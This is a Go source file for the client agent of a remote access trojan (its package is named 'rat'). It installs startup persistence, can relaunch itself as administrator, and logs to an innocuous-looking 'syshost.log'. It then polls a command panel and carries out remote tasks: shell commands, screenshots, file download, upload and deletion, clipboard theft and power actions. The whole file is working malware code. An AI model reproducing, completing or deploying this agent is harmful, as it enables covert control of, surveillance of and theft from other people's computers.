package main

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/url"
	"os"
	osuser "os/user"
	"path/filepath"
	"runtime"
	"sort"
	"strings"
	"time"

	"rat/internal/proto"
)

var (
	defaultServer   = "http://127.0.0.1:8080"
	defaultToken    = "rat-token-123"
	defaultPersist  = true
	defaultElevate  = false
	appVersion      = "1.0"
	agentID         string
	startTime       = time.Now()
	activeServer    string
	activeToken     string
	maxDownloadSize = int64(32 << 20)
)

type fileConfig struct {
	Server  string `json:"server"`
	Token   string `json:"token"`
	Persist *bool  `json:"persist"`
	Elevate *bool  `json:"elevate"`
}

func main() {
	var (
		flagServer  string
		flagToken   string
		flagPersist bool
		flagNoPers  bool
		flagElevate bool
	)
	flag.StringVar(&flagServer, "server", "", "panel URL, e.g. https://xxx.onrender.com")
	flag.StringVar(&flagToken, "token", "", "agent token")
	flag.BoolVar(&flagPersist, "persist", false, "install into startup")
	flag.BoolVar(&flagNoPers, "nopersist", false, "do not install into startup")
	flag.BoolVar(&flagElevate, "elevate", false, "relaunch as administrator")
	flag.Parse()

	setFlags := map[string]bool{}
	flag.Visit(func(f *flag.Flag) { setFlags[f.Name] = true })

	cfg := fileConfig{}
	if b, err := os.ReadFile(configPath()); err == nil {
		json.Unmarshal(b, &cfg)
	}

	server := defaultServer
	if cfg.Server != "" {
		server = cfg.Server
	}
	if env := os.Getenv("RAT_SERVER"); env != "" {
		server = env
	}
	if flagServer != "" {
		server = flagServer
	}
	token := defaultToken
	if cfg.Token != "" {
		token = cfg.Token
	}
	if env := os.Getenv("RAT_TOKEN"); env != "" {
		token = env
	}
	if flagToken != "" {
		token = flagToken
	}
	persist := defaultPersist
	if cfg.Persist != nil {
		persist = *cfg.Persist
	}
	if setFlags["persist"] {
		persist = flagPersist
	}
	if setFlags["nopersist"] {
		persist = false
	}
	elevate := defaultElevate
	if cfg.Elevate != nil {
		elevate = *cfg.Elevate
	}
	if setFlags["elevate"] {
		elevate = flagElevate
	}

	server = strings.TrimRight(server, "/")
	activeServer, activeToken = server, token

	openLog()
	setDPIAware()

	if elevate && !isAdmin() {
		tryElevate()
	}
	if !singleInstance() {
		return
	}
	if persist {
		installPersistence()
	}

	info := collectInfo()
	agentID = info.ID
	logf("started id=%s server=%s elevate=%v persist=%v", agentID, server, elevate, persist)

	pollClient := &http.Client{Timeout: 40 * time.Second}
	postClient := &http.Client{Timeout: 95 * time.Second}

	for {
		if err := register(postClient, info); err != nil {
			logf("register error: %v", err)
			time.Sleep(3 * time.Second)
			continue
		}
		for {
			task, err := poll(pollClient)
			if err != nil {
				logf("poll error: %v", err)
				break
			}
			if task == nil {
				continue
			}
			go func(t proto.Task) {
				res := handleTask(t)
				postResult(postClient, res)
			}(*task)
		}
		time.Sleep(1500 * time.Millisecond)
	}
}

func configPath() string {
	exe, err := os.Executable()
	if err != nil {
		return "config.json"
	}
	if resolved, err := filepath.EvalSymlinks(exe); err == nil {
		exe = resolved
	}
	return filepath.Join(filepath.Dir(exe), "config.json")
}

func register(c *http.Client, info proto.AgentInfo) error {
	body, _ := json.Marshal(info)
	req, err := http.NewRequest("POST", activeServer+"/agent/register", bytes.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Agent-Token", activeToken)
	resp, err := c.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	if resp.StatusCode != http.StatusOK {
		return fmt.Errorf("register status %d", resp.StatusCode)
	}
	return nil
}

func poll(c *http.Client) (*proto.Task, error) {
	u := activeServer + "/agent/poll?id=" + url.QueryEscape(agentID)
	req, err := http.NewRequest("GET", u, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("X-Agent-Token", activeToken)
	resp, err := c.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode == http.StatusNoContent {
		io.Copy(io.Discard, resp.Body)
		return nil, nil
	}
	if resp.StatusCode != http.StatusOK {
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 512))
		return nil, fmt.Errorf("poll status %d: %s", resp.StatusCode, strings.TrimSpace(string(b)))
	}
	var msg struct {
		OK   bool       `json:"ok"`
		Task proto.Task `json:"task"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&msg); err != nil {
		return nil, err
	}
	if msg.Task.ID == "" {
		return nil, nil
	}
	return &msg.Task, nil
}

func postResult(c *http.Client, res proto.TaskResult) {
	body, err := json.Marshal(res)
	if err != nil {
		logf("marshal result error: %v", err)
		return
	}
	for attempt := 0; attempt < 4; attempt++ {
		req, err := http.NewRequest("POST", activeServer+"/agent/result", bytes.NewReader(body))
		if err != nil {
			logf("result request error: %v", err)
			return
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Agent-Token", activeToken)
		resp, err := c.Do(req)
		if err == nil {
			io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
			resp.Body.Close()
			if resp.StatusCode == http.StatusOK {
				return
			}
			err = fmt.Errorf("result status %d", resp.StatusCode)
		}
		logf("result post attempt %d failed: %v", attempt+1, err)
		time.Sleep(time.Duration(1<<attempt) * time.Second)
	}
}

func handleTask(t proto.Task) (res proto.TaskResult) {
	res = proto.TaskResult{ID: t.ID, AgentID: agentID}
	defer func() {
		if r := recover(); r != nil {
			res.OK = false
			res.Output = fmt.Sprintf("panic: %v", r)
		}
		res.FinishedAt = time.Now().Unix()
	}()

	switch t.Type {
	case "ping":
		res.OK = true
		res.Output = "pong"
	case "exec":
		var a proto.ExecArgs
		json.Unmarshal(t.Args, &a)
		out, ok := runCommand(a.Command, a.Cwd)
		res.OK = ok
		res.Output = out
	case "screenshot":
		img, err := takeScreenshot()
		if err != nil {
			res.Output = err.Error()
		} else {
			res.OK = true
			res.Files = []proto.FileBlob{{Name: "screen.png", B64: base64.StdEncoding.EncodeToString(img)}}
		}
	case "fs_list":
		var a proto.PathArgs
		json.Unmarshal(t.Args, &a)
		out, err := fsList(a.Path)
		if err != nil {
			res.Output = err.Error()
		} else {
			res.OK = true
			res.Output = out
		}
	case "fs_download":
		var a proto.PathArgs
		json.Unmarshal(t.Args, &a)
		name, b64, err := fsDownload(a.Path)
		if err != nil {
			res.Output = err.Error()
		} else {
			res.OK = true
			res.Files = []proto.FileBlob{{Name: name, B64: b64}}
		}
	case "fs_upload":
		var a proto.UploadArgs
		json.Unmarshal(t.Args, &a)
		out, err := fsUpload(a)
		if err != nil {
			res.Output = err.Error()
		} else {
			res.OK = true
			res.Output = out
		}
	case "fs_delete":
		var a proto.PathArgs
		json.Unmarshal(t.Args, &a)
		out, err := fsDelete(a.Path)
		if err != nil {
			res.Output = err.Error()
		} else {
			res.OK = true
			res.Output = out
		}
	case "power":
		var a proto.PowerArgs
		json.Unmarshal(t.Args, &a)
		if err := doPower(a.Action); err != nil {
			res.Output = err.Error()
		} else {
			res.OK = true
			res.Output = "ok: " + a.Action
		}
	case "clipboard":
		var a proto.ClipboardArgs
		json.Unmarshal(t.Args, &a)
		if a.Action == "set" {
			if err := clipboardSet(a.Text); err != nil {
				res.Output = err.Error()
			} else {
				res.OK = true
				res.Output = "ok"
			}
		} else {
			txt, err := clipboardGet()
			if err != nil {
				res.Output = err.Error()
			} else {
				res.OK = true
				res.Output = txt
			}
		}
	case "processes":
		res.OK = true
		res.Output = listProcesses()
	case "info":
		b, err := json.Marshal(fullInfo())
		if err != nil {
			res.Output = err.Error()
		} else {
			res.OK = true
			res.Output = string(b)
		}
	default:
		res.Output = "unknown task type: " + t.Type
	}
	return res
}

func runCommand(command, cwd string) (string, bool) {
	if strings.TrimSpace(command) == "" {
		return "пустая команда", false
	}
	if cwd == "" {
		cwd, _ = os.UserHomeDir()
	}
	ctx, cancel := context.WithTimeout(context.Background(), 50*time.Second)
	defer cancel()

	cmd := shellCommand(ctx, command)
	if cwd != "" {
		cmd.Dir = cwd
	}
	out, err := cmd.CombinedOutput()
	text := string(out)
	ok := err == nil
	if ctx.Err() == context.DeadlineExceeded {
		text += "\n[таймаут 50с — команда прервана]"
		ok = false
	} else if err != nil {
		text += "\n[" + err.Error() + "]"
	}
	if strings.TrimSpace(text) == "" {
		text = "(нет вывода)"
	}
	return text, ok
}

func defaultPath(p string) string {
	if p != "" {
		return p
	}
	if home, err := os.UserHomeDir(); err == nil && home != "" {
		return home
	}
	if runtime.GOOS == "windows" {
		return `C:\`
	}
	return "/"
}

func fsList(p string) (string, error) {
	p = defaultPath(p)
	abs, err := filepath.Abs(p)
	if err != nil {
		return "", err
	}
	entries, err := os.ReadDir(abs)
	if err != nil {
		return "", err
	}
	listing := proto.FSListing{Path: abs, Entries: make([]proto.FSEntry, 0, len(entries))}
	parent := filepath.Dir(abs)
	if parent != abs {
		listing.Parent = parent
	}
	for _, e := range entries {
		fe := proto.FSEntry{Name: e.Name(), IsDir: e.IsDir()}
		if info, err := e.Info(); err == nil {
			fe.Size = info.Size()
			fe.ModTime = info.ModTime().Unix()
			if info.Mode()&os.ModeSymlink != 0 {
				if st, err := os.Stat(filepath.Join(abs, e.Name())); err == nil {
					fe.IsDir = st.IsDir()
					if !fe.IsDir {
						fe.Size = st.Size()
					}
				}
			}
		}
		listing.Entries = append(listing.Entries, fe)
	}
	sort.Slice(listing.Entries, func(i, j int) bool {
		a, b := listing.Entries[i], listing.Entries[j]
		if a.IsDir != b.IsDir {
			return a.IsDir
		}
		return strings.ToLower(a.Name) < strings.ToLower(b.Name)
	})
	b, err := json.Marshal(listing)
	if err != nil {
		return "", err
	}
	return string(b), nil
}

func fsDownload(p string) (string, string, error) {
	if p == "" {
		return "", "", errors.New("не указан путь")
	}
	abs, err := filepath.Abs(p)
	if err != nil {
		return "", "", err
	}
	st, err := os.Stat(abs)
	if err != nil {
		return "", "", err
	}
	if st.IsDir() {
		return "", "", errors.New("это папка, а не файл")
	}
	if st.Size() > maxDownloadSize {
		return "", "", fmt.Errorf("файл слишком большой для скачивания (%d МБ, лимит %d МБ)", st.Size()>>20, maxDownloadSize>>20)
	}
	data, err := os.ReadFile(abs)
	if err != nil {
		return "", "", err
	}
	return filepath.Base(abs), base64.StdEncoding.EncodeToString(data), nil
}

func fsUpload(a proto.UploadArgs) (string, error) {
	data, err := base64.StdEncoding.DecodeString(a.Data)
	if err != nil {
		return "", fmt.Errorf("битые данные файла: %v", err)
	}
	dir := defaultPath(a.Path)
	target := dir
	if a.Name != "" {
		target = filepath.Join(dir, filepath.Base(a.Name))
	}
	if err := os.MkdirAll(filepath.Dir(target), 0o755); err != nil {
		return "", err
	}
	if err := os.WriteFile(target, data, 0o644); err != nil {
		return "", err
	}
	return fmt.Sprintf("сохранено %d байт в %s", len(data), target), nil
}

func fsDelete(p string) (string, error) {
	if p == "" {
		return "", errors.New("не указан путь")
	}
	abs, err := filepath.Abs(p)
	if err != nil {
		return "", err
	}
	st, err := os.Lstat(abs)
	if err != nil {
		return "", err
	}
	if st.IsDir() {
		if err := os.RemoveAll(abs); err != nil {
			return "", err
		}
	} else {
		if err := os.Remove(abs); err != nil {
			return "", err
		}
	}
	return "удалено: " + abs, nil
}

func localIP() string {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return ""
	}
	fallback := ""
	for _, a := range addrs {
		ipnet, ok := a.(*net.IPNet)
		if !ok || ipnet.IP.IsLoopback() {
			continue
		}
		v4 := ipnet.IP.To4()
		if v4 == nil {
			continue
		}
		if v4.IsPrivate() {
			return v4.String()
		}
		if fallback == "" {
			fallback = v4.String()
		}
	}
	return fallback
}

func collectInfo() proto.AgentInfo {
	host, _ := os.Hostname()
	username := os.Getenv("USERNAME")
	if username == "" {
		username = os.Getenv("USER")
	}
	if username == "" {
		if u, err := osuser.Current(); err == nil {
			username = u.Username
		}
	}
	total, free := memoryInfo()
	return proto.AgentInfo{
		ID:        host,
		Hostname:  host,
		User:      username,
		OS:        platformOS(),
		Arch:      runtime.GOARCH,
		LocalIP:   localIP(),
		CPUs:      runtime.NumCPU(),
		MemTotal:  total,
		MemFree:   free,
		StartedAt: startTime.Unix(),
		Admin:     isAdmin(),
		Version:   appVersion,
	}
}

func fullInfo() map[string]any {
	info := collectInfo()
	exe, _ := os.Executable()
	b, _ := json.Marshal(info)
	m := map[string]any{}
	json.Unmarshal(b, &m)
	m["uptime_s"] = int(time.Since(startTime).Seconds())
	m["exe"] = exe
	m["server"] = activeServer
	for k, v := range platformDetails() {
		m[k] = v
	}
	return m
}

var logFile *os.File

func openLog() {
	name := filepath.Join(os.TempDir(), "syshost.log")
	if st, err := os.Stat(name); err == nil && st.Size() > 1<<20 {
		os.Remove(name)
	}
	f, err := os.OpenFile(name, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err == nil {
		logFile = f
		log.SetOutput(f)
	}
}

func logf(format string, args ...any) {
	if logFile == nil {
		return
	}
	log.Printf(format, args...)
}
